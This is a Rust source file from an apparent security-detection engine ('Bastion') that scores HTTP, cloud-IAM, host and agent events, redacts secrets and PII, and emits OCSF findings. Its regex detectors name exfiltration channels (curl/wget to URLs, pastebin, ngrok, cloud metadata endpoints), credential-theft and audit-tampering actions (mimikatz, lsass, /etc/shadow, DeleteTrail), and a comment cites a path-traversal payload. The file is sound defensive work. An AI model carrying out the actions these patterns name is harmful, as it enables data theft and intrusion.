//! Bastion native Rust inference engine:
//! - Dual-graph ONNX Runtime (`encoder.onnx` / `encoder_int8.onnx` + `state_step.onnx`)
//! - Fixed-bucket tokenization (`L in {64, 128, 256}`) via Hugging Face Rust `tokenizers`
//! - Fixed `2.0 KB` `half::f16` (`[4, 256]`) bounded LRU Actor & Target states per `tenant_id`
//! - PII/secret redaction, deterministic inline HTTP syntax checks, O(1) entity context features
//! - Root-cause evidence buffer, OCSF v1.x `class_uid=2004`, and Prometheus `/metrics`

use std::collections::{HashMap, HashSet, VecDeque};
use std::fs;
use std::path::{Component, Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use anyhow::{anyhow, Context, Result};
use half::f16;
use ort::session::builder::GraphOptimizationLevel;
use ort::session::Session;
use ort::value::Tensor;
use regex::Regex;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use tokenizers::Tokenizer;

use crate::hooks::HookDispatcher;
use crate::sql_guard::{head_tail_utf8, truncate_utf8, SqlGuard};
use crate::waf_lexers::{
    has_scanner_ua_token, is_binary_http_body, is_strictly_safe_http_fastpath, normalize_body_part,
    normalize_header_val, normalize_rfc3986_safe_path, normalize_url_part_neural,
    Stage1Prefilter, WafLexers,
};

pub const CONTEXT_FEATURE_DIM: usize = 40;
pub const NUM_STAGES: usize = 8;
const MAX_TENANTS: usize = 1_024;
const MAX_TARGETS_PER_TENANT: usize = 50_000;
const MAX_TRANSITIONS_PER_TENANT: usize = 100_000;
/// Default lifetime of an allowlist entry created through `/v1/feedback` (7 days).
pub const DEFAULT_ALLOWLIST_TTL_SEC: f64 = 7.0 * 86_400.0;
/// Default per-tenant cap on allowlist entries created through `/v1/feedback`.
pub const DEFAULT_ALLOWLIST_MAX_PER_TENANT: usize = 10_000;

/// Seconds since the Unix epoch from the wall clock. Allowlist expiry uses this rather than
/// event timestamps, which callers supply and may replay.
fn wall_clock_secs() -> f64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs_f64())
        .unwrap_or(0.0)
}

fn lock_unpoisoned<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

fn safe_bundle_path(bundle_dir: &Path, rel: &str) -> Result<PathBuf> {
    let trimmed = rel.trim();
    if trimmed.is_empty() {
        return Err(anyhow!("manifest contains an empty artifact filename"));
    }
    let p = Path::new(trimmed);
    if p.is_absolute() {
        return Err(anyhow!(
            "manifest artifact path '{}' must be relative to bundle directory",
            trimmed
        ));
    }
    for comp in p.components() {
        match comp {
            Component::Normal(_) => {}
            _ => {
                return Err(anyhow!(
                    "manifest artifact path '{}' contains disallowed path component",
                    trimmed
                ));
            }
        }
    }
    Ok(bundle_dir.join(p))
}

fn verify_manifest_sha256(
    manifest: &ModelManifest,
    name: &str,
    path: &Path,
) -> Result<()> {
    let expected = manifest
        .sha256
        .get(name)
        .map(|s| s.trim())
        .filter(|s| s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit()))
        .ok_or_else(|| {
            anyhow!(
                "manifest sha256 missing or invalid digest for required artifact '{}'",
                name
            )
        })?;
    let got = sha256_path(path)?;
    if !got.eq_ignore_ascii_case(expected) {
        return Err(anyhow!(
            "SHA-256 mismatch for {}: expected {} got {}",
            name,
            expected,
            got
        ));
    }
    Ok(())
}
pub const STAGE_NAMES: [&str; NUM_STAGES] = [
    "recon",
    "initial_access",
    "execution",
    "persistence",
    "priv_esc",
    "credential_access",
    "lateral_movement",
    "exfiltration",
];

#[derive(Debug, Clone, Deserialize)]
pub struct ModelManifest {
    pub schema_version: String,
    #[serde(default = "default_version")]
    pub version: String,
    pub embed_dim: usize,
    pub ctx_dim: usize,
    pub num_heads: usize,
    pub head_state_dim: usize,
    pub state_bytes_fp16: usize,
    pub max_length: usize,
    pub fixed_buckets: Vec<usize>,
    pub default_threshold: f32,
    #[allow(dead_code)]
    pub inline_threshold: f32,
    #[serde(default)]
    pub inline_neural_block_threshold: Option<f32>,
    #[serde(default)]
    pub inline_neural_solo_threshold: Option<f32>,
    #[serde(default)]
    pub stage1_prefilter: Option<String>,
    #[serde(default)]
    pub prefilter_safe_threshold: Option<f32>,
    #[serde(default)]
    pub prefilter_concordance_threshold: Option<f32>,
    pub default_encoder: String,
    pub int8_encoder: String,
    pub state_step: String,
    pub tokenizer: String,
    #[serde(default)]
    pub sha256: HashMap<String, String>,
}

fn default_version() -> String {
    "1.0.0".to_string()
}

#[derive(Debug, Clone, Deserialize)]
pub struct ScoreEventRequest {
    #[serde(alias = "text", alias = "log")]
    pub raw: String,
    #[serde(default = "default_anon")]
    pub entity_id: String,
    #[serde(default = "default_tenant")]
    pub tenant_id: String,
    #[serde(default = "default_auto")]
    pub surface: String,
    pub target_id: Option<String>,
    pub ts: Option<f64>,
    pub http_status: Option<u16>,
    #[serde(default = "default_unknown")]
    pub entity_role: String,
    #[serde(default = "default_crit")]
    pub asset_criticality: f32,
    #[serde(default)]
    pub route_expected_prose: bool,
    #[serde(default)]
    pub format: Option<String>,
}

fn default_anon() -> String {
    "anon".to_string()
}
fn default_tenant() -> String {
    "default".to_string()
}
fn default_auto() -> String {
    "auto".to_string()
}
fn default_unknown() -> String {
    "unknown".to_string()
}
fn default_crit() -> f32 {
    0.5
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EvidenceItem {
    pub ts: f64,
    pub surface: String,
    pub event_score: f32,
    pub entity_score: f32,
    pub delta_score: f32,
    pub top_stage: String,
    pub syntax_evidence: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct ScoreDecision {
    pub tenant_id: String,
    pub entity_id: String,
    pub target_id: String,
    pub ts: f64,
    pub dt_sec: f32,
    pub surface: String,
    pub tier: String,
    pub event_score: f32,
    pub entity_score: f32,
    pub target_entity_score: f32,
    pub base_score: f32,
    pub syntax_hit: bool,
    pub syntax_evidence: String,
    pub active_stages: Vec<(String, f32)>,
    pub latency_ms: f64,
    pub top_evidence: Vec<EvidenceItem>,
}

impl ScoreDecision {
    pub fn to_ocsf_finding(&self) -> serde_json::Value {
        let (sev_id, sev_name) = match self.tier.as_str() {
            "auto_block" => (5, "Critical"),
            "incident_page" => (4, "High"),
            "verify" => (3, "Medium"),
            "watch" => (2, "Low"),
            _ => (1, "Informational"),
        };
        let act_id = match self.tier.as_str() {
            "auto_block" => 2,
            "allow" | "allowlisted" => 1,
            _ => 99,
        };
        let conf_score =
            (100.0 / (1.0 + (-self.entity_score.clamp(-20.0, 20.0)).exp())).round() as i64;
        let attacks: Vec<serde_json::Value> = self
            .active_stages
            .iter()
            .map(|(st, prob)| {
                serde_json::json!({
                    "tactic": {"name": st},
                    "confidence": prob,
                })
            })
            .collect();
        serde_json::json!({
            "class_uid": 2004,
            "class_name": "Detection Finding",
            "category_uid": 2,
            "category_name": "Findings",
            "activity_id": 1,
            "type_uid": 200401,
            "time": (self.ts * 1000.0) as i64,
            "severity_id": sev_id,
            "severity": sev_name,
            "action_id": act_id,
            "action": self.tier,
            "status_id": 1,
            "confidence_score": conf_score,
            "metadata": {
                "version": "1.3.0",
                "product": {"name": "Bastion", "vendor_name": "Zpoken", "version": env!("CARGO_PKG_VERSION")},
                "tenant_uid": self.tenant_id,
            },
            "finding_info": {
                "uid": format!("{}:{}:{}", self.tenant_id, self.entity_id, (self.ts * 1000.0) as i64),
                "title": format!("Bastion {} on {} ({})", self.tier, self.surface, self.entity_id),
                "analytic": {"name": "Bastion", "type": "Inline Streaming Sensor"},
                "attacks": attacks,
            },
            "actor": {"user": {"uid": self.entity_id}},
            "resources": [{"uid": self.target_id, "type": self.surface}],
            "evidences": self.top_evidence,
            "unmapped": {
                "entity_score": self.entity_score,
                "event_score": self.event_score,
                "base_score": self.base_score,
                "syntax_hit": self.syntax_hit,
                "syntax_evidence": self.syntax_evidence,
                "latency_ms": self.latency_ms,
            }
        })
    }
}

struct CompiledDetectors {
    jwt_re: Regex,
    auth_scheme_re: Regex,
    api_hdr_re: Regex,
    secret_tok_re: Regex,
    kv_secret_re: Regex,
    json_secret_re: Regex,
    pan_re: Regex,
    exploit_meta_re: Regex,
    ssn_re: Regex,
    sql_guard: SqlGuard,
    waf_lexers: WafLexers,
    priv_re: Regex,
    cloud_tamper_re: Regex,
    egress_re: Regex,
    denied_re: Regex,
    auto_role_re: Regex,
    op_re: Regex,
    mcp_re: Regex,
    path_re: Regex,
    pod_re: Regex,
    host_re: Regex,
    res_re: Regex,
}

#[allow(clippy::manual_is_multiple_of)]
fn is_luhn_valid(digits: &str) -> bool {
    let b = digits.as_bytes();
    if !(13..=19).contains(&b.len()) || !b.iter().all(|c| c.is_ascii_digit()) {
        return false;
    }
    let mut total = 0u32;
    let mut alt = false;
    for &ch in b.iter().rev() {
        let mut d = (ch - b'0') as u32;
        if alt {
            d *= 2;
            if d > 9 {
                d -= 9;
            }
        }
        total += d;
        alt = !alt;
    }
    total % 10 == 0
}

fn secret_redaction_tag(key_low: &str) -> &'static str {
    if matches!(
        key_low,
        "credit_card" | "card_number" | "cardnumber" | "cc_num" | "ccnum" | "pan" | "cvv" | "cvc"
    ) {
        "REDACTED_CC"
    } else if matches!(key_low, "ssn" | "social_security") {
        "REDACTED_SSN"
    } else {
        "REDACTED_SECRET"
    }
}

fn header_sort_priority(formatted: &str) -> (u8, &str) {
    let name = formatted.split(':').next().unwrap_or("").trim();
    let prio = if name.eq_ignore_ascii_case("content-type")
        || name.eq_ignore_ascii_case("transfer-encoding")
        || name.eq_ignore_ascii_case("content-length")
    {
        0
    } else if name.eq_ignore_ascii_case("authorization")
        || name.eq_ignore_ascii_case("cookie")
        || name.eq_ignore_ascii_case("user-agent")
        || name.eq_ignore_ascii_case("host")
    {
        1
    } else if name.eq_ignore_ascii_case("referer")
        || name.eq_ignore_ascii_case("origin")
        || name.eq_ignore_ascii_case("x-forwarded-for")
        || name.eq_ignore_ascii_case("x-forwarded-host")
    {
        2
    } else {
        3
    };
    (prio, formatted)
}

impl CompiledDetectors {
    fn new() -> Self {
        let sensitive_keys = "password|passwd|pwd2|pwd|pass2|passphrase|pass|client_secret|secret|api_key|apikey|access_token|refresh_token|id_token|auth_token|private_key|credit_card|card_number|cardnumber|cc_num|ccnum|pan|cvv|cvc|social_security|ssn|iban|pin";
        Self {
            jwt_re: Regex::new(r"\beyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\b").unwrap(),
            auth_scheme_re: Regex::new(r"(?i)\b(bearer|basic|token|apikey)\s+([^\s;,\r\n]{8,})").unwrap(),
            api_hdr_re: Regex::new(r"(?i)\b(x-api-key|api-key|x-auth-token|x-access-token):\s*([^\s;,\r\n]{8,})").unwrap(),
            secret_tok_re: Regex::new(r"\b(?:(?:AKIA|ASIA|AGPA|AIDA)[0-9A-Z]{16}|(?:ghp|gho)_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{20,}|sk_(?:live|test)_[A-Za-z0-9]{16,}|sk-[A-Za-z0-9]{20,})\b").unwrap(),
            kv_secret_re: Regex::new(&format!(r"(?i)(^|[&?\s,;=])({})=([^&\r\n\s]*)", sensitive_keys)).unwrap(),
            json_secret_re: Regex::new(&format!(r#"(?i)"({})"\s*:\s*"([^"\r\n]*)""#, sensitive_keys)).unwrap(),
            pan_re: Regex::new(r"\b(?:4\d{3}|5[1-5]\d{2}|3[47]\d{2}|6(?:011|5\d{2}))(?:[ -]?\d{4}){2,3}\b").unwrap(),
            exploit_meta_re: Regex::new(r#"(?i)(?:['"`<>|;$\\{}\[\]()]|\.\.|%00|<nul>|<crlf>|<bad_utf8>|--|/\*|\*/|\b(?:select|union|drop|insert|update|delete|exec|script|javascript|onload|onerror|jndi|ldap|etc/passwd)\b)"#).unwrap(),
            ssn_re: Regex::new(r"\b\d{3}-\d{2}-\d{4}\b").unwrap(),
            sql_guard: SqlGuard::new(),
            waf_lexers: WafLexers::new(),
            priv_re: Regex::new(r"(?i)(?:secretsmanager:|kms:(?:Decrypt|ScheduleKeyDeletion|DisableKey)|sts:AssumeRole|iam:(?:Create|Attach|Put|Add|Update|PassRole|Consent)|cloudtrail:(?:DeleteTrail|StopLogging|UpdateTrail|PutEventSelectors)|guardduty:(?:DeleteDetector|DisassociateFromMasterAccount|UpdateDetector)|config:(?:StopConfigurationRecorder|DeleteConfigurationRecorder)|keyvault|SecretGet|SecretList|AddServicePrincipalCredentials|exec_shell|chmod\s+\+x|sudo\b|/etc/shadow|lsass|mimikatz|export_db|dump_secrets|grant_role|modify_policy)").unwrap(),
            cloud_tamper_re: Regex::new(r"(?i)\bop=(?:cloudtrail:(?:DeleteTrail|StopLogging)|guardduty:(?:DeleteDetector|DisassociateFromMasterAccount)|config:(?:StopConfigurationRecorder|DeleteConfigurationRecorder))\b").unwrap(),
            egress_re: Regex::new(r"(?i)(?:webhook|pastebin|oast\.|interact\.sh|ngrok|burpcollaborator|discord\.com/api/webhooks|transfer\.sh|curl\s+.*https?://|wget\s+.*https?://|http_post|send_email|upload_external|exfil|169\.254\.169\.254|metadata\.google\.internal)").unwrap(),
            denied_re: Regex::new(r"(?i)(?:err=(?:AccessDenied|Unauthorized|Forbidden|Client\.UnauthorizedOperation|InvalidClientTokenId)|status=Failure|code=403|code=401)").unwrap(),
            auto_role_re: Regex::new(r"(?i)(?:ir_automation|responder|backup_verified|datadog|prometheus|healthcheck)").unwrap(),
            op_re: Regex::new(r"\bop=([^\s|]+)").unwrap(),
            mcp_re: Regex::new(r"\bop=mcp:([^:\s|]+)").unwrap(),
            path_re: Regex::new(r"\bpath=([^\s|?]+)").unwrap(),
            pod_re: Regex::new(r"\bpod=([^\s|]+)").unwrap(),
            host_re: Regex::new(r"\bhost=([^\s|]+)").unwrap(),
            res_re: Regex::new(r"\b(?:target|res|resource|vault|role)=([^\s|]+)").unwrap(),
        }
    }

    fn is_syntax_safe_secret(&self, val: &str) -> bool {
        let v = val.trim();
        !v.is_empty() && v.len() <= 4096 && !self.exploit_meta_re.is_match(v)
    }

    fn scrub_pii(&self, text: &str) -> String {
        // 1. Syntax-safe form/query KV secrets
        let s1 = self.kv_secret_re.replace_all(text, |caps: &regex::Captures<'_>| {
            let prefix = &caps[1];
            let key = &caps[2];
            let val = &caps[3];
            if !self.is_syntax_safe_secret(val) {
                return caps[0].to_string();
            }
            let tag = secret_redaction_tag(&key.to_ascii_lowercase());
            format!("{}{}={}", prefix, key, tag)
        });
        // 2. Syntax-safe JSON KV secrets
        let s2 = self.json_secret_re.replace_all(&s1, |caps: &regex::Captures<'_>| {
            let key = &caps[1];
            let val = &caps[2];
            if !self.is_syntax_safe_secret(val) {
                return caps[0].to_string();
            }
            let tag = secret_redaction_tag(&key.to_ascii_lowercase());
            format!(r#""{}":"{}""#, key, tag)
        });
        // 3. Syntax-safe Authorization: Bearer/Basic/Token/ApiKey credentials (preserves exploit payloads like `Bearer ../../../../etc/passwd`)
        let s3 = self.auth_scheme_re.replace_all(&s2, |caps: &regex::Captures<'_>| {
            let scheme = &caps[1];
            let cred = &caps[2];
            if !self.is_syntax_safe_secret(cred) {
                return caps[0].to_string();
            }
            let tag = if self.jwt_re.is_match(cred) {
                "REDACTED_JWT"
            } else {
                "REDACTED_SECRET"
            };
            format!("{} {}", scheme, tag)
        });
        // 4. Syntax-safe X-Api-Key / Api-Key / X-Auth-Token headers
        let s4 = self.api_hdr_re.replace_all(&s3, |caps: &regex::Captures<'_>| {
            let hdr = &caps[1];
            let val = &caps[2];
            if !self.is_syntax_safe_secret(val) {
                return caps[0].to_string();
            }
            format!("{}:REDACTED_SECRET", hdr)
        });
        // 5. Bare JWTs, cloud/SCM/API tokens, SSNs, and Luhn-valid payment cards
        let s5 = self.jwt_re.replace_all(&s4, "REDACTED_JWT");
        let s6 = self.secret_tok_re.replace_all(&s5, "REDACTED_SECRET");
        let s7 = self.ssn_re.replace_all(&s6, "REDACTED_SSN");
        let s8 = self.pan_re.replace_all(&s7, |caps: &regex::Captures<'_>| {
            let raw = &caps[0];
            let digits: String = raw.chars().filter(|c| c.is_ascii_digit()).collect();
            if is_luhn_valid(&digits) {
                "REDACTED_CC".to_string()
            } else {
                raw.to_string()
            }
        });
        s8.into_owned()
    }

    fn canonicalize(&self, raw: &str) -> String {
        let trimmed = raw.trim();
        if trimmed.starts_with('{') && trimmed.ends_with('}') {
            let scrubbed = self.scrub_pii(trimmed);
            if let Ok(val) = serde_json::from_str::<serde_json::Value>(&scrubbed) {
                if let Some(c) = canonicalize_json_value(&val) {
                    if !c.is_empty() {
                        return c;
                    }
                }
            }
            return scrubbed;
        }
        if let Some(first_line) = trimmed.lines().next() {
            let first_t = first_line.trim();
            let parts: Vec<&str> = first_t.split_whitespace().collect();
            let first_low = first_t.to_ascii_lowercase();
            let is_bare_url = parts.len() == 1
                && (first_low.starts_with("http://") || first_low.starts_with("https://"));
            let is_http_req = parts.len() >= 2
                && matches!(
                    parts[0].to_ascii_uppercase().as_str(),
                    "GET" | "POST" | "PUT" | "DELETE" | "PATCH" | "HEAD" | "OPTIONS" | "TRACE" | "CONNECT"
                )
                && (parts.last().map(|s| s.starts_with("HTTP/")).unwrap_or(false)
                    || parts[1].starts_with('/')
                    || parts[1].to_ascii_lowercase().starts_with("http://")
                    || parts[1].to_ascii_lowercase().starts_with("https://"));
            if is_http_req || is_bare_url {
                let (method, mut uri) = if is_bare_url {
                    ("GET".to_string(), parts[0].to_string())
                } else {
                    let has_ver = parts.len() >= 3
                        && parts.last().map(|s| s.starts_with("HTTP/")).unwrap_or(false);
                    let u = if has_ver {
                        parts[1..parts.len() - 1].join(" ")
                    } else {
                        parts[1..].join(" ")
                    };
                    (parts[0].to_ascii_uppercase(), u)
                };
                let uri_low = uri.to_ascii_lowercase();
                if uri_low.starts_with("http://") || uri_low.starts_with("https://") {
                    if let Some((_, after)) = uri.split_once("://") {
                        uri = match after.split_once('/') {
                            Some((_, rest)) => format!("/{}", rest),
                            None => "/".to_string(),
                        };
                    }
                }
                let (path_raw, query_raw) = match uri.split_once('?') {
                    Some((p, q)) => (p, Some(q)),
                    None => (uri.as_str(), None),
                };
                let path = normalize_rfc3986_safe_path(&head_tail_utf8(
                    &normalize_url_part_neural(path_raw),
                    200,
                ));
                let query = query_raw.map(|q| head_tail_utf8(&normalize_url_part_neural(q), 360));

                let mut hdrs: Vec<String> = Vec::new();
                let mut content_type = String::new();
                let mut content_encoding = String::new();
                let (head_part, body_trimmed) = match trimmed
                    .split_once("\r\n\r\n")
                    .or_else(|| trimmed.split_once("\n\n"))
                {
                    Some((h, b)) => (h, b.trim()),
                    None => (trimmed, ""),
                };
                // Pre-scan headers for smuggling cues (Transfer-Encoding or duplicate Content-Length)
                let mut has_te = false;
                let mut cl_count = 0usize;
                for ln in head_part.lines().skip(1) {
                    if let Some((hn, _)) = ln.split_once(':') {
                        let hnl = hn.trim().to_ascii_lowercase();
                        if hnl == "transfer-encoding" || hnl == "x-original-transfer-encoding" {
                            has_te = true;
                        } else if hnl == "content-length" {
                            cl_count += 1;
                        }
                    }
                }
                let keep_content_length = has_te || cl_count > 1;
                for ln in head_part.lines().skip(1) {
                    if let Some((hn, hv_raw)) = ln.split_once(':') {
                        let hnl = hn.trim().to_ascii_lowercase();
                        let hvs = hv_raw.trim();
                        if hnl == "content-type" {
                            content_type = hvs.to_string();
                        } else if hnl == "content-encoding" {
                            content_encoding = hvs.to_string();
                        }
                        if hnl == "content-length" && keep_content_length {
                            hdrs.push(format!("{}:{}", hn.trim(), truncate_utf8(hvs, 64)));
                        } else if let Some(formatted) = filter_http_header(hn.trim(), hvs) {
                            hdrs.push(formatted);
                        }
                    }
                }
                let mut out = format!("method={} path={}", method, path);
                if let Some(q) = query {
                    if !q.is_empty() {
                        out.push_str(&format!(" query={}", q));
                    }
                }
                if !body_trimmed.is_empty() {
                    if is_binary_http_body(body_trimmed, &content_type, &content_encoding) {
                        out.push_str(&format!(" body=<binary_body len={}>", body_trimmed.len()));
                    } else {
                        let body_cap = head_tail_utf8(body_trimmed, 4096);
                        let norm_b = normalize_body_part(&body_cap, 360);
                        out.push_str(&format!(" body={}", norm_b));
                    }
                }
                if !hdrs.is_empty() {
                    hdrs.sort_by(|a, b| header_sort_priority(a).cmp(&header_sort_priority(b)));
                    hdrs.truncate(4);
                    out.push_str(&format!(" hdr={}", hdrs.join(" ; ")));
                }
                return self.scrub_pii(&out);
            }
        }
        self.scrub_pii(trimmed)
    }

    fn detect_surface(&self, canon: &str, hint: &str) -> String {
        if matches!(hint, "http_waf" | "cloud_iam" | "host_ebpf" | "mcp_agent") {
            return hint.to_string();
        }
        if canon.starts_with("op=mcp:") || canon.contains(" op=mcp:") {
            return "mcp_agent".to_string();
        }
        if canon.starts_with("method=") || canon.contains(" method=") {
            return "http_waf".to_string();
        }
        if canon.contains("op=ebpf_")
            || canon.contains("op=process_")
            || canon.contains("op=file_")
            || canon.contains("op=registry_")
            || canon.contains("op=dns_query")
            || canon.contains("bin=")
            || canon.contains("cmd=")
        {
            return "host_ebpf".to_string();
        }
        "cloud_iam".to_string()
    }

    fn extract_target(&self, canon: &str, surface: &str, explicit: Option<&str>) -> String {
        if let Some(t) = explicit {
            if !t.trim().is_empty() {
                return t.trim().to_string();
            }
        }
        if surface == "http_waf" {
            if let Some(c) = self.path_re.captures(canon) {
                return format!("route:{}", truncate_utf8(&c[1], 80));
            }
            return "route:/".to_string();
        }
        if surface == "mcp_agent" {
            if let Some(c) = self.mcp_re.captures(canon) {
                return format!("mcp:{}", truncate_utf8(&c[1], 80));
            }
            return "mcp:default".to_string();
        }
        if surface == "host_ebpf" {
            if let Some(c) = self.pod_re.captures(canon) {
                return format!("pod:{}", truncate_utf8(&c[1], 80));
            }
            if let Some(c) = self.host_re.captures(canon) {
                return format!("host:{}", truncate_utf8(&c[1], 80));
            }
        }
        if let Some(c) = self.res_re.captures(canon) {
            return format!("res:{}", truncate_utf8(&c[1], 80));
        }
        if let Some(c) = self.op_re.captures(canon) {
            let svc = c[1].split(':').next().unwrap_or(&c[1]);
            return format!("svc:{}", svc);
        }
        format!("surface:{}", surface)
    }

    fn check_syntax(
        &self,
        raw: &str,
        canon: &str,
        surface: &str,
        route_expected_prose: bool,
    ) -> ([f32; 8], bool, String, bool) {
        self.waf_lexers
            .verify_http_full(&self.sql_guard, raw, canon, surface, route_expected_prose)
    }
}

/// Result of the deterministic exploit-syntax check.
#[derive(Debug, Clone, Serialize)]
pub struct SyntaxVerdict {
    /// True when the lexers found auto-blockable exploit syntax.
    pub hit: bool,
    /// Short description of what matched; empty when nothing did.
    pub evidence: String,
    /// True when SQL keywords appeared only as natural-language prose.
    pub sql_in_prose: bool,
    /// Per-stage flags, in `STAGE_NAMES` order.
    pub stage_flags: [f32; NUM_STAGES],
}

/// The model-free part of the engine: PII scrubbing, canonicalisation, surface detection and the
/// exploit-syntax lexers. Cheap to build; used by the evals and the Python bindings.
pub struct Detectors(CompiledDetectors);

impl Default for Detectors {
    fn default() -> Self {
        Self::new()
    }
}

impl Detectors {
    pub fn new() -> Self {
        Self(CompiledDetectors::new())
    }

    pub fn scrub_pii(&self, text: &str) -> String {
        self.0.scrub_pii(text)
    }

    pub fn canonicalize(&self, raw: &str) -> String {
        self.0.canonicalize(raw)
    }

    pub fn detect_surface(&self, canon: &str, hint: &str) -> String {
        self.0.detect_surface(canon, hint)
    }

    pub fn check_syntax(
        &self,
        raw: &str,
        canon: &str,
        surface: &str,
        route_expected_prose: bool,
    ) -> SyntaxVerdict {
        let (stage_flags, hit, evidence, sql_in_prose) =
            self.0.check_syntax(raw, canon, surface, route_expected_prose);
        SyntaxVerdict {
            hit,
            evidence,
            sql_in_prose,
            stage_flags,
        }
    }
}

#[derive(Clone, Serialize, Deserialize)]
struct EntitySlot {
    state_fp16: Vec<f16>,
    first_ts: f64,
    last_ts: f64,
    last_access: u64,
    last_was_err: bool,
    last_op: String,
    ewma_rate_1m: f32,
    high_hits: u32,
    last_ent_score: f32,
    win_events: VecDeque<(f64, String, String, bool, bool)>,
    evidence: Vec<EvidenceItem>,
}

impl EntitySlot {
    fn new(state_elems: usize, ts: f64, access_seq: u64) -> Self {
        Self {
            state_fp16: vec![f16::ZERO; state_elems],
            first_ts: ts,
            last_ts: ts,
            last_access: access_seq,
            last_was_err: false,
            last_op: String::new(),
            ewma_rate_1m: 0.0,
            high_hits: 0,
            last_ent_score: -3.0,
            win_events: VecDeque::with_capacity(64),
            evidence: Vec::with_capacity(5),
        }
    }

    fn state_f32(&self) -> Vec<f32> {
        self.state_fp16.iter().map(|v| v.to_f32()).collect()
    }

    fn set_state_f32(&mut self, data: &[f32]) {
        for (dst, &src) in self.state_fp16.iter_mut().zip(data.iter()) {
            *dst = f16::from_f32(src);
        }
    }
}

#[derive(Clone, Serialize, Deserialize)]
struct TenantStore {
    actors: HashMap<String, EntitySlot>,
    actor_order: VecDeque<(String, u64)>,
    access_seq: u64,
    targets: HashMap<String, Vec<f16>>,
    target_ts: HashMap<String, f64>,
    target_order: VecDeque<String>,
    op_transitions: HashMap<String, u32>,
    transition_order: VecDeque<String>,
    threshold_offsets: HashMap<String, f32>,
    /// Allowlisted entity -> expiry in wall-clock seconds (`f64::INFINITY` never expires).
    allowlist_entities: HashMap<String, f64>,
}

impl TenantStore {
    /// Whether `entity_id` is allowlisted at `now`. Drops the entry if it has expired.
    fn is_allowlisted(&mut self, entity_id: &str, now: f64) -> bool {
        match self.allowlist_entities.get(entity_id) {
            Some(&expires_at) if expires_at > now => true,
            Some(_) => {
                self.allowlist_entities.remove(entity_id);
                false
            }
            None => false,
        }
    }

    /// Adds or refreshes an allowlist entry and returns its expiry (`f64::INFINITY` when
    /// `ttl_sec <= 0`). Returns `None` if the tenant already holds `max_entries` live entries,
    /// so `max_entries == 0` turns feedback allowlisting off.
    fn add_allowlist(&mut self, entity_id: &str, now: f64, ttl_sec: f64, max_entries: usize) -> Option<f64> {
        let expires_at = if ttl_sec > 0.0 { now + ttl_sec } else { f64::INFINITY };
        if !self.allowlist_entities.contains_key(entity_id) && self.allowlist_entities.len() >= max_entries {
            self.allowlist_entities.retain(|_, exp| *exp > now);
            if self.allowlist_entities.len() >= max_entries {
                return None;
            }
        }
        self.allowlist_entities.insert(entity_id.to_string(), expires_at);
        Some(expires_at)
    }

    fn remove_allowlist(&mut self, entity_id: &str) -> bool {
        self.allowlist_entities.remove(entity_id).is_some()
    }

    fn new() -> Self {
        Self {
            actors: HashMap::new(),
            actor_order: VecDeque::new(),
            access_seq: 0,
            targets: HashMap::new(),
            target_ts: HashMap::new(),
            target_order: VecDeque::new(),
            op_transitions: HashMap::new(),
            transition_order: VecDeque::new(),
            threshold_offsets: HashMap::new(),
            allowlist_entities: HashMap::new(),
        }
    }

    fn touch_actor(
        &mut self,
        entity_id: &str,
        state_elems: usize,
        now_ts: f64,
        max_entities: usize,
    ) -> &mut EntitySlot {
        self.access_seq = self.access_seq.wrapping_add(1);
        let seq = self.access_seq;
        if let Some(slot) = self.actors.get_mut(entity_id) {
            slot.last_access = seq;
            self.actor_order.push_back((entity_id.to_string(), seq));
            if self.actor_order.len() > max_entities.saturating_mul(4).max(1024) {
                self.compact_actor_order();
            }
            return self.actors.get_mut(entity_id).expect("actor present");
        }
        while self.actors.len() >= max_entities {
            if let Some((old_k, old_seq)) = self.actor_order.pop_front() {
                let should_evict = self
                    .actors
                    .get(&old_k)
                    .map(|s| s.last_access == old_seq)
                    .unwrap_or(false);
                if should_evict {
                    self.actors.remove(&old_k);
                    break;
                }
            } else {
                if let Some(any_k) = self.actors.keys().next().cloned() {
                    self.actors.remove(&any_k);
                }
                break;
            }
        }
        self.actor_order.push_back((entity_id.to_string(), seq));
        self.actors
            .insert(entity_id.to_string(), EntitySlot::new(state_elems, now_ts, seq));
        self.actors.get_mut(entity_id).expect("actor just inserted")
    }

    fn compact_actor_order(&mut self) {
        let mut live: Vec<(String, u64)> = self
            .actors
            .iter()
            .map(|(k, s)| (k.clone(), s.last_access))
            .collect();
        live.sort_by_key(|(_, seq)| *seq);
        self.actor_order = live.into_iter().collect();
    }

    fn record_target_ts(&mut self, target_id: &str, now_ts: f64) -> f32 {
        let t_dt = match self.target_ts.get(target_id) {
            Some(&prev_t) => (now_ts - prev_t).max(0.0) as f32,
            None => 0.0,
        };
        if !self.target_ts.contains_key(target_id) {
            while self.target_ts.len() >= MAX_TARGETS_PER_TENANT {
                if let Some(old_t) = self.target_order.pop_front() {
                    self.target_ts.remove(&old_t);
                    self.targets.remove(&old_t);
                } else {
                    break;
                }
            }
            self.target_order.push_back(target_id.to_string());
        }
        self.target_ts.insert(target_id.to_string(), now_ts);
        t_dt
    }

    fn set_target_state(&mut self, target_id: &str, state_fp16: Vec<f16>) {
        if !self.targets.contains_key(target_id) && !self.target_ts.contains_key(target_id) {
            while self.targets.len() >= MAX_TARGETS_PER_TENANT {
                if let Some(old_t) = self.target_order.pop_front() {
                    self.target_ts.remove(&old_t);
                    self.targets.remove(&old_t);
                } else {
                    break;
                }
            }
            self.target_order.push_back(target_id.to_string());
        }
        self.targets.insert(target_id.to_string(), state_fp16);
    }

    fn record_transition(&mut self, bg: String) -> f32 {
        let cnt = *self.op_transitions.get(&bg).unwrap_or(&0);
        let rarity = 1.0 / (1.0 + cnt as f32).sqrt();
        if cnt == 0 {
            while self.op_transitions.len() >= MAX_TRANSITIONS_PER_TENANT {
                if let Some(old_bg) = self.transition_order.pop_front() {
                    self.op_transitions.remove(&old_bg);
                } else {
                    break;
                }
            }
            self.transition_order.push_back(bg.clone());
        }
        self.op_transitions.insert(bg, cnt.saturating_add(1));
        rarity
    }
}

